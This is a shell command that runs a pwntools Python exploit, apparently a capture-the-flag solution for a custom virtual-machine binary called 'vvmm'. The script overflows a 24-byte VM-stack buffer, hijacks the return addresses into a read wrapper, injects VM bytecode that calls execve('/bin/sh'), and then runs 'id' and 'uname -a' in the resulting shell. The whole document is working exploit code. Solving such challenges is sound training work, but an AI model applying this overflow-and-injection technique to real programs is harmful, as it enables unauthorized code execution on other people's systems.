cd /home/kali/ctf/mvmp
python3 <<'PYEOF'
# Local verification of the mvmp exploit (run from dir containing ./vvmm + ./vmcode)
from pwn import *
context(arch='amd64', os='linux', log_level='info')

io = process(['./vvmm'])

DEST  = 0x200
BINSH = 0x216

# injected vmcode: execve("/bin/sh", NULL, NULL)
vm  = b'\x0f\x00' + p32(BINSH)   # mov r0, &"/bin/sh"
vm += b'\x0f\x01' + p32(0)       # mov r1, 0  (argv=NULL)
vm += b'\x0f\x02' + p32(0)       # mov r2, 0  (envp=NULL)
vm += b'\xd0\x00\x00\x3b'        # syscall 59 execve (case 52)
vm += b'/bin/sh\x00'

# stage 1: overflow the 24-byte VM-stack buffer (max 60 bytes before mmap end)
payload1  = b'A' * 24
payload1 += p32(0xbb)             # get_name ret -> read wrapper (0xbb)
payload1 += p32(DEST)             # read-wrapper ret -> injected code
payload1 += p32(0)                # fd
payload1 += p32(DEST)             # read destination
payload1 += p32(len(vm))          # read count
payload1 += b'B' * (60 - len(payload1))

io.recvuntil(b"What's your name?\n")
io.send(payload1)
io.recvuntil(b"hello ")
io.send(vm)

sleep(0.4)
io.sendline(b'echo SHELL_OBTAINED; id; uname -a')
sleep(0.4)
print(io.recvrepeat(2).decode(errors='replace'))
io.close()
PYEOF
